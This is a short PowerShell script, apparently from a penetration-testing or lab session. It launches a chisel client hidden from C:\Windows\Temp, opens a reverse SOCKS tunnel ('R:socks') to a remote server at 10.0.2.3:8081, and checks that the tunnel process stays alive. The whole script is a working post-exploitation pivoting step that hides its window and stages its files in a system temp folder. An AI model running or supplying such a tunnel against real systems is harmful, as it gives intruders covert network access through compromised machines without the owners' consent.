$ErrorActionPreference='Continue'
Stop-Process -Name chisel -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\Windows\Temp\chisel.out','C:\Windows\Temp\chisel.err' -Force -ErrorAction SilentlyContinue
$p = Start-Process -FilePath 'C:\Windows\Temp\chisel.exe' -ArgumentList 'client','10.0.2.3:8081','R:socks' -WindowStyle Hidden -RedirectStandardOutput 'C:\Windows\Temp\chisel.out' -RedirectStandardError 'C:\Windows\Temp\chisel.err' -PassThru
Start-Sleep -Seconds 5
Write-Output ("CHISEL_RUNNING=" + (-not $p.HasExited) + " PID=" + $p.Id)
if (Test-Path 'C:\Windows\Temp\chisel.out') { Write-Output ("OUT: " + ((Get-Content 'C:\Windows\Temp\chisel.out' -Tail 6) -join ' | ')) }
if (Test-Path 'C:\Windows\Temp\chisel.err') { Write-Output ("ERR: " + ((Get-Content 'C:\Windows\Temp\chisel.err' -Tail 6) -join ' | ')) }
